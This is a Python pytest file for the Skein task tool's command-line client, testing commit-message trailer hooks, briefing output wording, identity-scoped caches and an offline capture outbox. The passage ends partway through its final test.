"""The stdlib CLI: git-trailer parsing and user-visible wording."""

import contextlib
import importlib.util
import json
import re
import sys
import threading
import time
from argparse import Namespace
from email.message import Message
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

import pytest


def _load_cli():
    spec = importlib.util.spec_from_file_location(
        "skein_cli", Path(__file__).parents[2] / "cli" / "skein_cli.py"
    )
    cli = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(cli)
    return cli


def test_cli_trailer_regex():
    cli = _load_cli()
    msg = "Fix auth\n\nCloses-Task: #12\nRefs-Task: 7\n"
    assert cli.TRAILER.findall(msg) == [("Closes", "12"), ("Refs", "7")]


def test_my_day_renders_the_shared_attention_projection(monkeypatch, capsys, tmp_path):
    cli = _load_cli()
    monkeypatch.setattr(cli, "CONFIG_PATH", tmp_path / "config.json")
    briefing = {
        "user": "mira",
        "date": "2026-08-15",
        "attention": [
            {
                "group": "review",
                "audience": "you",
                "label": "proposal #9: update the task",
                "reason": "proposed by agent - applies only after a human verdict",
            },
            {
                "group": "commit",
                "audience": "you",
                "label": "promise #4: send the report",
                "reason": "due 2026-08-15",
            },
            {
                "group": "notice",
                "audience": "you",
                "label": "The deploy is complete.",
                "reason": "for you - dismiss when read",
            },
            {
                "group": "decide",
                "audience": "team",
                "label": "intake #3: API request",
                "reason": "needs an accept, defer, or decline",
            },
        ],
        "pending_reviews_total": 4,
        "needs_you": {
            "notifications": [{"message": "Proposal #9 needs review"}],
        },
        "your_work": {"tasks": []},
        "team": {"todays_events": []},
    }
    monkeypatch.setattr(cli, "api", lambda *a, **k: briefing)

    cli.cmd_my_day(Namespace(cached=False))
    out = capsys.readouterr().out

    assert out.count("proposal #9: update the task") == 1
    assert "Proposal #9 needs review" not in out
    assert "The deploy is complete." in out
    assert "[Promise] promise #4" in out
    assert "[commit]" not in out
    assert "3 more proposals await a verdict" in out
    assert "## Needs you" in out
    assert "## Team queues" in out


def test_task_list_asks_the_server_for_open_rows(monkeypatch, capsys):
    cli = _load_cli()
    paths = []

    def request(method, path, body=None):
        paths.append(path)
        return {"open": [], "done": []} if path == "/api/tasks/browse" else []

    monkeypatch.setattr(cli, "api", request)
    cli.cmd_tasks(Namespace(action="list", all=False))
    cli.cmd_tasks(Namespace(action="list", all=True))
    assert paths == ["/api/tasks?status=open", "/api/tasks/browse"]
    assert capsys.readouterr().out == ""


def test_task_all_combines_the_browse_slices_without_duplicates(monkeypatch, capsys):
    cli = _load_cli()
    task = {
        "id": 7,
        "priority": "low",
        "status": "done",
        "title": "one row",
        "assignee": "",
    }
    monkeypatch.setattr(
        cli,
        "api",
        lambda *args, **kwargs: {"open": [task], "done": [task]},
    )
    cli.cmd_tasks(Namespace(action="list", all=True))
    assert capsys.readouterr().out.count("#7 one row") == 1


def test_review_list_carries_the_pending_cursor(monkeypatch, capsys):
    cli = _load_cli()
    paths = []
    rows = [
        {"id": 8, "summary": "first", "proposed_by": "agent"},
        {"id": 9, "summary": "second", "proposed_by": "agent"},
    ]

    def request(method, path, body=None):
        paths.append(path)
        return rows

    monkeypatch.setattr(cli, "api", request)
    monkeypatch.setattr(cli, "load_config", lambda: {"key": "configured"})
    cli.cmd_review(Namespace(action="list", id=None, note="", after=7, limit=2, send_back=False))
    out = capsys.readouterr().out
    assert paths == ["/api/review?status=pending&after=7&limit=2"]
    assert "More proposals can follow" in out
    assert "--after 9" in out


def test_model_prints_the_shared_server_summary(monkeypatch, capsys):
    cli = _load_cli()
    calls = []
    payload = {
        "summary": {
            "scope": "team_default",
            "note": "This is the team default. Persona overrides can use a different model or parameters.",
            "rows": [
                {
                    "id": "provider",
                    "label": "Provider",
                    "value": "ollama",
                    "source": "SKEIN_MODEL_PROVIDER",
                },
                {
                    "id": "output_cap",
                    "label": "Output cap",
                    "value": "Set in parameters (value hidden)",
                    "source": "SKEIN_MODEL_PARAMS_FILE",
                },
                {
                    "id": "vision_sidecar",
                    "label": "Vision sidecar",
                    "value": "qwen3.5:cloud",
                    "source": "SKEIN_VISION_MODEL",
                },
                {
                    "id": "model_menu",
                    "label": "Model menu",
                    "value": "2 models",
                    "source": "SKEIN_MODELS_FILE",
                },
            ],
        },
        # the command reads only the safe summary, never neighboring fields
        "secret": "must-not-print",
    }

    def request(method, path, body=None):
        calls.append((method, path, body))
        return payload

    monkeypatch.setattr(cli, "api", request)
    cli.cmd_model(Namespace())
    out = capsys.readouterr().out

    assert calls == [("GET", "/api/settings/model", None)]
    assert out.index("Provider") < out.index("Output cap") < out.index("Vision sidecar")
    assert (
        "This is the team default. Persona overrides can use a different model or parameters."
        in out
    )
    assert "SKEIN_MODEL_PROVIDER" in out
    assert "Set in parameters (value hidden)" in out
    assert "qwen3.5:cloud" in out
    assert "SKEIN_VISION_MODEL" in out
    assert "2 models" in out
    assert "SKEIN_MODELS_FILE" in out
    assert "must-not-print" not in out


def test_model_names_an_old_server_instead_of_crashing(monkeypatch):
    cli = _load_cli()
    monkeypatch.setattr(cli, "api", lambda *a, **k: {"model": "old"})
    with pytest.raises(SystemExit) as exc:
        cli.cmd_model(Namespace())
    assert str(exc.value) == (
        "error: the server does not provide the model summary. Upgrade Skein on the server."
    )


def test_cli_settle_says_promise(monkeypatch, capsys):
    """The reader's word is promise (docs/LEXICON.md row 1); `commitment`
    stays on the wire only. The frontend sweep in one-wording.test.ts cannot
    see this surface, so the CLI pins its own wording."""
    cli = _load_cli()
    monkeypatch.setattr(cli, "api", lambda *a, **k: {})
    cli.cmd_promises(Namespace(action="settle", id=3, status="kept"))
    out = capsys.readouterr().out
    assert "promise #3 kept" in out
    assert "commitment" not in out


def test_the_commit_hook_fires_on_a_dash_m_commit(tmp_path):
    """git's $2 is "message" for `git commit -m`, which is how most commits
    are written and the case where the trailer helps most - nobody sees an
    editor to add it by hand. Skipping every non-empty source skipped exactly
    that. merge and squash stay skipped: their message is assembled from other
    commits, and a trailer there would claim this commit closed the task."""
    import subprocess

    cli = _load_cli()
    hook = tmp_path / "prepare-commit-msg"
    hook.write_text(cli.COMMIT_MSG_HOOK)
    repo = tmp_path / "repo"
    repo.mkdir()
    # a branch with NO commits yet: `git init`, then `skein task start`, then
    # the first commit. rev-parse cannot resolve HEAD here, so the hook reads
    # symbolic-ref instead - otherwise it misses the commit that starts the work.
    subprocess.run(
        ["git", "init", "-q", "-b", "task/42-do-the-thing"],  # noqa: S607 - git/sh on PATH, tmp_path repo
        cwd=repo,
        capture_output=True,
    )

    def message_after(source: str) -> str:
        msg = tmp_path / "MSG"
        msg.write_text("wire it up\n")
        subprocess.run(  # noqa: S603 - git/sh on PATH, tmp_path repo
            ["sh", str(hook), str(msg), source],  # noqa: S607 - git/sh on PATH, tmp_path repo
            cwd=repo,
            check=False,
        )
        return msg.read_text()

    # Refs, not Closes: every commit on a task branch gets this trailer and
    # most of them are work in progress
    assert "Refs-Task: #42" in message_after("")  # editor
    assert "Refs-Task: #42" in message_after("message")  # git commit -m
    assert "Refs-Task" not in message_after("merge")
    assert "Refs-Task" not in message_after("squash")


def test_the_commit_hook_ignores_a_branch_that_names_no_task(tmp_path):
    import subprocess

    cli = _load_cli()
    hook = tmp_path / "prepare-commit-msg"
    hook.write_text(cli.COMMIT_MSG_HOOK)
    repo = tmp_path / "repo"
    repo.mkdir()
    subprocess.run(
        ["git", "init", "-q", "-b", "main"],  # noqa: S607 - git/sh on PATH, tmp_path repo
        cwd=repo,
        capture_output=True,
    )
    msg = tmp_path / "MSG"
    msg.write_text("unrelated work\n")
    subprocess.run(  # noqa: S603 - git/sh on PATH, tmp_path repo
        ["sh", str(hook), str(msg), ""],  # noqa: S607 - git/sh on PATH, tmp_path repo
        cwd=repo,
        check=False,
    )
    assert msg.read_text() == "unrelated work\n"


def test_the_branch_slug_is_git_safe():
    cli = _load_cli()
    # git refuses a ref with a space, a double dot, or a trailing dot
    assert cli._slug("Ship the thing: fast!") == "ship-the-thing-fast"
    assert cli._slug("  ...odd.. Title  ") == "odd-title"
    assert cli._slug("a" * 3 + " b c d e f g h") == "aaa-b-c-d-e-f"  # capped at six words


def test_a_new_identity_drops_the_previous_ones_caches(monkeypatch, capsys, tmp_path):
    """`my-day --cached` printed the previous identity's briefing after a key
    or name change, private task titles included."""
    cli = _load_cli()
    monkeypatch.setattr(cli, "CONFIG_PATH", tmp_path / "config.json")
    cli.cmd_config(Namespace(url="http://s", key="sk-skein-ava", user=""))
    for name in ("my-day.cache", "attention.cache"):
        (tmp_path / name).write_text("ava's private day")
    cli.cmd_config(Namespace(url="", key="", user=""))  # no change keeps them
    assert (tmp_path / "my-day.cache").exists()
    cli.cmd_config(Namespace(url="", key="sk-skein-bo", user=""))
    assert not (tmp_path / "my-day.cache").exists()
    assert not (tmp_path / "attention.cache").exists()


def test_a_cached_briefing_answers_only_the_identity_that_fetched_it(monkeypatch, capsys, tmp_path):
    """SKEIN_API_KEY changes the identity without `skein config`, and
    `my-day --cached` printed the previous person's briefing."""
    import pytest

    cli = _load_cli()
    monkeypatch.setattr(cli, "CONFIG_PATH", tmp_path / "config.json")
    cli.cmd_config(Namespace(url="http://s", key="", user=""))
    monkeypatch.setenv("SKEIN_API_KEY", "sk-skein-ava")
    owner = cli._queue_owner(cli._connection())
    (tmp_path / "my-day.cache").write_text(f"{owner}\nava private title")
    cli.cmd_my_day(Namespace(cached=True))
    assert "ava private title" in capsys.readouterr().out
    monkeypatch.setenv("SKEIN_API_KEY", "sk-skein-bo")
    with pytest.raises(SystemExit):
        cli.cmd_my_day(Namespace(cached=True))
    assert "ava private title" not in capsys.readouterr().out


def test_attention_porcelain_says_nothing_when_nothing_waits(monkeypatch, capsys, tmp_path):
    """A prompt segment that renders "0" is noise on every line of a clean
    day, and one that raises ruins every line."""
    cli = _load_cli()
    monkeypatch.setattr(cli, "CONFIG_PATH", tmp_path / "config.json")
    monkeypatch.setattr(cli, "api_quiet", lambda *a, **k: {"count": 0})
    cli.cmd_attention(Namespace(porcelain=True))
    assert capsys.readouterr().out == ""


def test_attention_is_silent_and_short_when_the_server_is_down(monkeypatch, capsys, tmp_path):
    """The real failure is api_quiet returning None, not raising - it catches
    everything. What must hold: no output, no raise, and a SHORT timeout,
    because a host that drops packets never refuses the connection and the
    caller waits the whole budget on every keystroke."""
    cli = _load_cli()
    monkeypatch.setattr(cli, "CONFIG_PATH", tmp_path / "config.json")
    seen = {}

    def down(method, path, body=None, timeout=15):
        seen["timeout"] = timeout
        return None

    monkeypatch.setattr(cli, "api_quiet", down)
    cli.cmd_attention(Namespace(porcelain=True))
    assert capsys.readouterr().out == ""
    assert seen["timeout"] <= 2, "a shell prompt cannot wait on the API default"


def test_a_failed_attention_is_remembered_so_the_prompt_stops_asking(monkeypatch, capsys, tmp_path):
    """The cache gates on its MTIME. Writing only on success left the file
    untouched, so the age check never applied and a dead backend was retried
    on every prompt - a stall per keystroke, forever."""
    cli = _load_cli()
    monkeypatch.setattr(cli, "CONFIG_PATH", tmp_path / "config.json")
    calls = {"n": 0}

    def down(*a, **k):
        calls["n"] += 1
        return None

    monkeypatch.setattr(cli, "api_quiet", down)
    cli.cmd_attention(Namespace(porcelain=True))
    cli.cmd_attention(Namespace(porcelain=True))
    cli.cmd_attention(Namespace(porcelain=True))
    assert calls["n"] == 1, "the failure was not stamped - every prompt asks again"
    assert capsys.readouterr().out == ""


def test_attention_says_what_happened_when_it_is_not_a_prompt(monkeypatch, capsys, tmp_path):
    """--porcelain stays silent because a prompt cannot carry an explanation.
    The bare command can, and must: a lone "?" is a failure rendered as data."""
    cli = _load_cli()
    monkeypatch.setattr(cli, "CONFIG_PATH", tmp_path / "config.json")
    monkeypatch.setattr(cli, "api_quiet", lambda *a, **k: None)
    cli.cmd_attention(Namespace(porcelain=False))
    out = capsys.readouterr().out
    # not "did not answer": api_quiet also returns for a server that ANSWERED
    # with 401/429/5xx, and that wording sends the reader to check a running
    # server
    assert "could not give a count" in out
    assert "?" not in out


def test_attention_computes_its_plural(monkeypatch, capsys, tmp_path):
    cli = _load_cli()
    monkeypatch.setattr(cli, "CONFIG_PATH", tmp_path / "config.json")
    monkeypatch.setattr(cli, "api_quiet", lambda *a, **k: {"count": 1})
    cli.cmd_attention(Namespace(porcelain=False))
    assert "1 thing waiting on you" in capsys.readouterr().out


def test_a_capture_survives_a_dead_server_and_files_later(monkeypatch, capsys, tmp_path):
    """The one write a person makes mid-thought. Losing it to a dead server is
    the failure the outbox exists to prevent."""
    cli = _load_cli()
    monkeypatch.setattr(cli, "CONFIG_PATH", tmp_path / "config.json")
    monkeypatch.setattr(cli, "OUTBOX", tmp_path / "outbox.jsonl")
    monkeypatch.setattr(cli, "api_quiet", lambda *a, **k: None)  # server down
    cli.cmd_capture(Namespace(text=["todo:", "fix", "it"], team=False))
    assert "saved locally" in capsys.readouterr().out
    assert (tmp_path / "outbox.jsonl").exists()

    sent = []
    monkeypatch.setattr(
        cli, "api_quiet", lambda m, p, b=None, **k: sent.append((p, b)) or {"ok": 1}
    )
    assert cli.flush_outbox() == 1
    [(path, body)] = sent
    assert path == "/api/capture"
    assert body["text"] == "todo: fix it"
    # minted at cmd_capture, so the re-send carries the SAME key and the
    # server files nothing twice
    assert len(body["capture_key"]) == 32
    # the row leaves only after the server accepts it
    assert not (tmp_path / "outbox.jsonl").exists()


@pytest.mark.parametrize(
    ("text", "said"),
    [
        ("todo: renew the cert by 2027-01-15", "task #1 · due 2027-01-15"),
        ("todo: renew the cert soon", "task #1 · no due date"),
        ("req: a dashboard", "request #1"),
    ],
)
def test_the_capture_receipt_names_the_date_and_the_audience(
    client, monkeypatch, capsys, text, said
):
    from conftest import _strong

    cli = _load_cli()
    for headers, audience in (
        (_strong(client), "only you"),
        ({"X-User": "tester"}, "everyone on the roster"),
    ):
        monkeypatch.setattr(
            cli,
            "api_quiet",
            lambda m, p, b, headers=headers, **k: client.post(p, json=b, headers=headers).json(),
        )
        cli.cmd_capture(Namespace(text=[text], team=False))
        assert capsys.readouterr().out.strip() == f"captured as {said} · visible to {audience}"
        said = said.replace("#1", "#2")


def test_queued_capture_stays_with_its_original_connection(monkeypatch, tmp_path):
    cli = _load_cli()
    monkeypatch.setattr(cli, "CONFIG_PATH", tmp_path / "config.json")
    monkeypatch.setattr(cli, "OUTBOX", tmp_path / "outbox.jsonl")
    original = {"url": "https://original.invalid", "key": "original-test-key", "user": "alice"}
    cli.save_config(original)
    cli._queue("/api/capture", {"text": "private draft", "capture_key": "stable"})
    stored = cli.OUTBOX.read_text()
    assert "original-test-key" not in stored
    sent = []
    monkeypatch.setattr(cli, "api_quiet", lambda *a, **k: sent.append(a) or {})
    for replacement in (
        {**original, "url": "https://other.invalid"},
        {**original, "key": "other-test-key"},
        {**original, "user": "bob"},
    ):
        cli.save_config(replacement)
        assert cli.flush_outbox() == 0
        assert sent == []
        assert cli.OUTBOX.exists()
    cli.save_config(original)
    assert cli.flush_outbox() == 1


def test_an_interrupted_flush_is_recovered(monkeypatch, tmp_path):
    cli = _load_cli()
    monkeypatch.setattr(cli, "CONFIG_PATH", tmp_path / "config.json")
    monkeypatch.setattr(cli, "OUTBOX", tmp_path / "outbox.jsonl")
    cli._queue("/api/capture", {"text": "draft", "capture_key": "stable"})
    monkeypatch.setattr(
        cli, "api_quiet", lambda *a, **k: (_ for _ in ()).throw(KeyboardInterrupt())
    )
    with pytest.raises(KeyboardInterrupt):
        cli.flush_outbox()
    sent = []
    monkeypatch.setattr(cli, "api_quiet", lambda *a, **k: sent.append(a[2]) or {})
    assert cli.flush_outbox() == 1
    assert sent == [{"text": "draft", "capture_key": "stable"}]
    assert not list(tmp_path.glob("*.sending"))


def test_a_legacy_capture_without_ownership_is_retained(monkeypatch, tmp_path, capsys):
    cli = _load_cli()
    monkeypatch.setattr(cli, "CONFIG_PATH", tmp_path / "config.json")
    monkeypatch.setattr(cli, "OUTBOX", tmp_path / "outbox.jsonl")
    cli.OUTBOX.write_text(json.dumps({"path": "/api/capture", "body": {"text": "legacy"}}) + "\n")
    sent = []
    monkeypatch.setattr(cli, "api_quiet", lambda *a, **k: sent.append(a) or {})
    assert cli.flush_outbox() == 0
    assert sent == []
    assert "legacy" in cli.OUTBOX.read_text()
    assert "original" in capsys.readouterr().err


def test_queue_delivery_uses_the_connection_it_checked(monkeypatch, tmp_path):
    import io

    cli = _load_cli()
    monkeypatch.setattr(cli, "CONFIG_PATH", tmp_path / "config.json")
    monkeypatch.setattr(cli, "OUTBOX", tmp_path / "outbox.jsonl")
    cli.save_config({"url": "https://original.invalid", "key": "original-test"})
    cli._queue("/api/capture", {"text": "draft", "capture_key": "stable"})
    quiet = cli.api_quiet
    requests = []

    def change_config_before_delivery(*args, **kwargs):
        cli.save_config({"url": "https://other.invalid", "key": "other-test"})
        return quiet(*args, **kwargs)

    monkeypatch.setattr(cli, "api_quiet", change_config_before_delivery)
    monkeypatch.setattr(
        cli.urllib.request,
        "urlopen",
        lambda request, **kwargs: requests.append(request) or io.BytesIO(b"{}"),
    )
    assert cli.flush_outbox() == 1
    assert requests[0].full_url == "https://original.invalid/api/capture"
    assert requests[0].headers["Authorization"] == "Bearer original-test"


def test_a_second_flusher_cannot_steal_an_active_claim(monkeypatch, tmp_path):
    cli = _load_cli()
    monkeypatch.setattr(cli, "CONFIG_PATH", tmp_path / "config.json")
    monkeypatch.setattr(cli, "OUTBOX", tmp_path / "outbox.jsonl")
    cli._queue("/api/capture", {"text": "draft", "capture_key": "stable"})
    calls = []

    def send(*args, **kwargs):
        calls.append(args[2])
        assert cli.flush_outbox() == 0
        return {}

    monkeypatch.setattr(cli, "api_quiet", send)
    assert cli.flush_outbox() == 1
    assert len(calls) == 1


def test_a_failed_flush_keeps_everything_it_did_not_send(monkeypatch, tmp_path):
    """A queue that drops the tail because row two failed loses work the
    person believed was captured."""
    cli = _load_cli()
    monkeypatch.setattr(cli, "OUTBOX", tmp_path / "outbox.jsonl")
    monkeypatch.setattr(cli, "CONFIG_PATH", tmp_path / "config.json")
    for i in range(3):
        cli._queue("/api/capture", {"text": f"note {i}"})

    calls = {"n": 0}

    def flaky(*a, **k):
        calls["n"] += 1
        return {"ok": 1} if calls["n"] == 1 else None

    monkeypatch.setattr(cli, "api_quiet", flaky)
    assert cli.flush_outbox() == 1
    left = [json.loads(x) for x in (tmp_path / "outbox.jsonl").read_text().splitlines()]
    assert [r["body"]["text"] for r in left] == ["note 1", "note 2"]


def test_the_hook_reads_only_a_real_task_number(tmp_path):
    """Three definitions of a task branch exist - this hook, BRANCH_RE, and
    services/forge.py. `task/12abc` was accepted by the shell one alone, which
    would have closed task 12 from an unrelated branch."""
    import subprocess

    cli = _load_cli()
    hook = tmp_path / "prepare-commit-msg"
    hook.write_text(cli.COMMIT_MSG_HOOK)

    def trailer_for(branch: str) -> str:
        repo = tmp_path / branch.replace("/", "_")
        repo.mkdir(exist_ok=True)
        subprocess.run(  # noqa: S603 - git/sh on PATH, tmp_path repo
            ["git", "init", "-q", "-b", branch],  # noqa: S607 - git/sh on PATH, tmp_path repo
            cwd=repo,
            capture_output=True,
        )
        msg = repo / "MSG"
        msg.write_text("work\n")
        subprocess.run(  # noqa: S603 - git/sh on PATH, tmp_path repo
            ["sh", str(hook), str(msg), ""],  # noqa: S607 - git/sh on PATH, tmp_path repo
            cwd=repo,
            check=False,
        )
        return msg.read_text()

    assert "Refs-Task: #42" in trailer_for("task/42-slug")
    assert "Refs-Task: #42" in trailer_for("task/42")
    assert "Refs-Task" not in trailer_for("task/12abc")
    assert "Refs-Task" not in trailer_for("task/nodigits")

    # the hook and `skein pr-body` (BRANCH_RE) read the same branches, and
    # services/forge.py reads every one of them too
    from app.services import forge

    for branch in (
        "task/42-slug",
        "task/42",
        "task/42/sub",
        "task/12abc",
        "task/nodigits",
        "task/\u0664\u0662/task-7",
        "task/1234567890/task-7",
    ):
        hook_id = "Refs-Task: #" in trailer_for(branch)
        cli_id = cli.BRANCH_RE.match(branch) is not None
        assert hook_id == cli_id, branch
        if cli_id:
            assert forge._BRANCH.search(branch), branch


def test_the_hook_leaves_an_existing_trailer_alone(tmp_path):
    """A hand-written `Refs-Task: #42` must not gain a `Closes-Task: #42`
    beneath it - that turns a commit which REFERENCED a task into one that
    closes it. The guard used a GNU-only BRE alternation, which BSD grep reads
    as a literal pipe."""
    import subprocess

    cli = _load_cli()
    hook = tmp_path / "prepare-commit-msg"
    hook.write_text(cli.COMMIT_MSG_HOOK)
    repo = tmp_path / "repo"
    repo.mkdir()
    subprocess.run(
        ["git", "init", "-q", "-b", "task/42-slug"],  # noqa: S607 - git/sh on PATH, tmp_path repo
        cwd=repo,
        capture_output=True,
    )
    msg = repo / "MSG"
    msg.write_text("work\n\nRefs-Task: #42\n")
    subprocess.run(  # noqa: S603 - git/sh on PATH, tmp_path repo
        ["sh", str(hook), str(msg), ""],  # noqa: S607 - git/sh on PATH, tmp_path repo
        cwd=repo,
        check=False,
    )
    assert msg.read_text() == "work\n\nRefs-Task: #42\n"


def test_a_refused_capture_is_not_queued_as_if_the_server_were_down(monkeypatch, capsys, tmp_path):
    """A 4xx is the server's verdict and will be the same verdict forever.
    Queueing it promised a filing that could never happen, exited 0 on a write
    that did not land, and parked every later capture behind it."""
    import urllib.error

    cli = _load_cli()
    monkeypatch.setattr(cli, "CONFIG_PATH", tmp_path / "config.json")
    monkeypatch.setattr(cli, "OUTBOX", tmp_path / "outbox.jsonl")
    refusal = urllib.error.HTTPError("u", 422, "Unprocessable", Message(), None)
    monkeypatch.setattr(cli, "api_quiet", lambda *a, **k: refusal)

    def loud(*a, **k):
        raise SystemExit("error: text too long")

    monkeypatch.setattr(cli, "api", loud)
    with contextlib.suppress(SystemExit):
        cli.cmd_capture(Namespace(text=["todo:", "x"], team=False))
    assert not (tmp_path / "outbox.jsonl").exists()


@pytest.mark.parametrize("status", (429, 500, 502, 503, 504, 599))
def test_a_retryable_capture_is_queued(status, monkeypatch, capsys, tmp_path):
    import urllib.error

    cli = _load_cli()
    monkeypatch.setattr(cli, "CONFIG_PATH", tmp_path / "config.json")
    monkeypatch.setattr(cli, "OUTBOX", tmp_path / "outbox.jsonl")
    retryable = urllib.error.HTTPError("u", status, "retry", Message(), None)
    monkeypatch.setattr(cli, "api_quiet", lambda *a, **k: retryable)
    monkeypatch.setattr(
        cli,
        "api",
        lambda *a, **k: pytest.fail("a retryable response must not be retried inline"),
    )

    cli.cmd_capture(Namespace(text=["todo:", "keep", "me"], team=False))
    assert "saved locally" in capsys.readouterr().out
    assert cli._UNREACHABLE is True  # main() will not retry it immediately
    [row] = [json.loads(line) for line in cli.OUTBOX.read_text().splitlines()]
    assert row["body"]["text"] == "todo: keep me"
    assert len(row["body"]["capture_key"]) == 32


@pytest.mark.parametrize("status", (429, 500, 502, 503, 504, 599))
def test_a_retryable_flush_keeps_the_current_row_and_tail(status, monkeypatch, tmp_path):
    import urllib.error

    cli = _load_cli()
    monkeypatch.setattr(cli, "CONFIG_PATH", tmp_path / "config.json")
    monkeypatch.setattr(cli, "OUTBOX", tmp_path / "outbox.jsonl")
    for i in range(3):
        cli._queue("/api/capture", {"text": f"note {i}", "capture_key": f"k{i}"})
    retryable = urllib.error.HTTPError("u", status, "retry", Message(), None)
    monkeypatch.setattr(cli, "api_quiet", lambda *a, **k: retryable)

    assert cli.flush_outbox() == 0
    left = [json.loads(line) for line in cli.OUTBOX.read_text().splitlines()]
    assert [row["body"]["text"] for row in left] == ["note 0", "note 1", "note 2"]


def test_outbox_mutations_share_one_cross_process_lock(monkeypatch, tmp_path):
    cli = _load_cli()
    monkeypatch.setattr(cli, "CONFIG_PATH", tmp_path / "config.json")
    monkeypatch.setattr(cli, "OUTBOX", tmp_path / "outbox.jsonl")
    started = threading.Event()
    finished = threading.Event()

    def append():
        started.set()
        cli._queue("/api/capture", {"text": "concurrent"})
        finished.set()

    with cli._outbox_lock():
        writer = threading.Thread(target=append)
        writer.start()
        assert started.wait(2)
        assert not finished.wait(0.1), "append did not wait for the shared file lock"
    writer.join(2)
    assert finished.is_set()
    assert "concurrent" in cli.OUTBOX.read_text()


def test_a_poison_row_is_dropped_instead_of_blocking_the_queue(monkeypatch, capsys, tmp_path):
    """A row the server permanently refuses is dropped. Rewritten to the head
    of the queue on every flush, it makes every later capture wait behind a
    row that can never send."""
    import urllib.error

    cli = _load_cli()
    monkeypatch.setattr(cli, "CONFIG_PATH", tmp_path / "config.json")
    monkeypatch.setattr(cli, "OUTBOX", tmp_path / "outbox.jsonl")
    cli._queue("/api/capture", {"text": "poison"})
    cli._queue("/api/capture", {"text": "good"})

    refusal = urllib.error.HTTPError("u", 422, "Unprocessable", Message(), None)
    monkeypatch.setattr(
        cli, "api_quiet", lambda m, p, b=None, **k: refusal if b["text"] == "poison" else {"ok": 1}
    )
    assert cli.flush_outbox() == 1
    assert not (tmp_path / "outbox.jsonl").exists()
    assert "refused and dropped" in capsys.readouterr().err


def test_a_corrupt_line_does_not_wedge_the_queue(monkeypatch, tmp_path):
    """A crash mid-append can truncate one line. Raising there made every
    capture behind it unreachable for the life of the file, silently."""
    cli = _load_cli()
    monkeypatch.setattr(cli, "CONFIG_PATH", tmp_path / "config.json")
    outbox = tmp_path / "outbox.jsonl"
    monkeypatch.setattr(cli, "OUTBOX", outbox)
    cli._queue("/api/capture", {"text": "survivor"})
    outbox.write_text('{"path": "/api/capture", "bo\n' + outbox.read_text())

    sent = []
    monkeypatch.setattr(cli, "api_quiet", lambda m, p, b=None, **k: sent.append(b) or {"ok": 1})
    assert cli.flush_outbox() == 1
    assert sent == [{"text": "survivor"}]


def test_a_capture_made_during_a_flush_is_not_destroyed(monkeypatch, tmp_path):
    """A flush that reads the file and then truncates it destroys anything a
    second shell appended in between - the opposite direction from the
    duplication the at-least-once note calls safe."""
    cli = _load_cli()
    monkeypatch.setattr(cli, "CONFIG_PATH", tmp_path / "config.json")
    monkeypatch.setattr(cli, "OUTBOX", tmp_path / "outbox.jsonl")
    cli._queue("/api/capture", {"text": "first"})

    def send_then_interleave(m, p, b=None, **k):
        cli._queue("/api/capture", {"text": "arrived mid-flush"})
        return {"ok": 1}

    monkeypatch.setattr(cli, "api_quiet", send_then_interleave)
    assert cli.flush_outbox() == 1
    left = [json.loads(x) for x in (tmp_path / "outbox.jsonl").read_text().splitlines()]
    assert [r["body"]["text"] for r in left] == ["arrived mid-flush"]


def test_the_commit_hook_references_a_task_and_never_closes_it(tmp_path):
    """Every commit on a task branch gets this trailer, and most of them are
    work in progress. `Closes-Task:` marked the task done on the first "wip"
    commit and stamped completed_at, which then fed cycle time, throughput and
    the interrupt-load finding with a lie. `skein pr-body` emits Closes-Task
    where a merge genuinely ends the work."""
    import subprocess

    skein_cli = _load_cli()
    assert "Refs-Task:" in skein_cli.COMMIT_MSG_HOOK
    assert "Closes-Task: #%s" not in skein_cli.COMMIT_MSG_HOOK

    hook = tmp_path / "prepare-commit-msg"
    hook.write_text(skein_cli.COMMIT_MSG_HOOK)
    hook.chmod(0o755)
    msg = tmp_path / "MSG"
    msg.write_text("wip: nothing works yet\n")
    repo = tmp_path / "repo"
    repo.mkdir()
    subprocess.run(
        ["git", "init", "-q", "-b", "task/5-thing"],  # noqa: S607 - git on PATH
        cwd=repo,
        check=True,
    )
    out = subprocess.run(  # noqa: S603 - sh on PATH, tmp_path repo
        ["sh", str(hook), str(msg)],  # noqa: S607 - sh on PATH
        cwd=repo,
        capture_output=True,
        text=True,
        check=False,
    )
    assert out.returncode == 0, out.stderr
    body = msg.read_text()
    assert "Refs-Task: #5" in body
    assert "Closes-Task" not in body


def test_installing_hooks_never_destroys_one_that_is_already_there(tmp_path):
    """These two slots are commitizen, gitlint and husky territory, and the
    loss is unrecoverable."""
    import os
    import subprocess
    import types

    skein_cli = _load_cli()
    hooks = tmp_path / ".git" / "hooks"
    hooks.mkdir(parents=True)
    mine = hooks / "prepare-commit-msg"
    mine.write_text("#!/bin/sh\n# hand written, years of tweaks\n")
    (hooks / "post-commit").write_text("#!/bin/sh\n# also mine\n")
    subprocess.run(
        ["git", "init", "-q"],  # noqa: S607 - git on PATH
        cwd=tmp_path,
        check=True,
    )
    cwd = os.getcwd()
    try:
        os.chdir(tmp_path)
        skein_cli.cmd_install_hooks(types.SimpleNamespace(force=False))
        assert "years of tweaks" in mine.read_text()
        skein_cli.cmd_install_hooks(types.SimpleNamespace(force=True))
        assert "Refs-Task" in mine.read_text()
    finally:
        os.chdir(cwd)


def test_the_outbox_does_not_retry_a_host_this_process_already_missed(monkeypatch, tmp_path):
    """The flush runs after every command. Against a dead host it paid a
    second full timeout re-sending the row the command had just queued - 30
    seconds for `skein capture`, the command that exists so a thought is
    never lost."""
    cli = _load_cli()
    monkeypatch.setattr(cli, "OUTBOX", tmp_path / "outbox.jsonl")
    cli.OUTBOX.write_text(json.dumps({"path": "/api/capture", "body": {"text": "x"}}) + "\n")

    # Through api_quiet with a dead transport, NOT by calling
    # _mark_unreachable() by hand: setting the flag myself pins only that the
    # flush READS it. Both call sites could be deleted - restoring the full
    # 30-second double timeout - and a hand-set flag would still pass.
    import urllib.error

    tries = []

    def dead(*a, **k):
        tries.append(a)
        raise urllib.error.URLError("connection refused")

    monkeypatch.setattr(cli.urllib.request, "urlopen", dead)
    assert cli.api_quiet("POST", "/api/capture", {"text": "x"}) is None
    assert len(tries) == 1

    assert cli.flush_outbox() == 0
    assert len(tries) == 1, "the flush retried a host the command already failed to reach"
    assert cli.OUTBOX.exists(), "the queued capture must survive"


def test_a_live_host_answering_badly_does_not_count_as_unreachable(monkeypatch, tmp_path):
    """A JSONDecodeError is not a transport failure. Marking it one suppressed
    the flush AND queued a capture the server had already accepted, which
    duplicates on the next run."""
    import io

    cli = _load_cli()
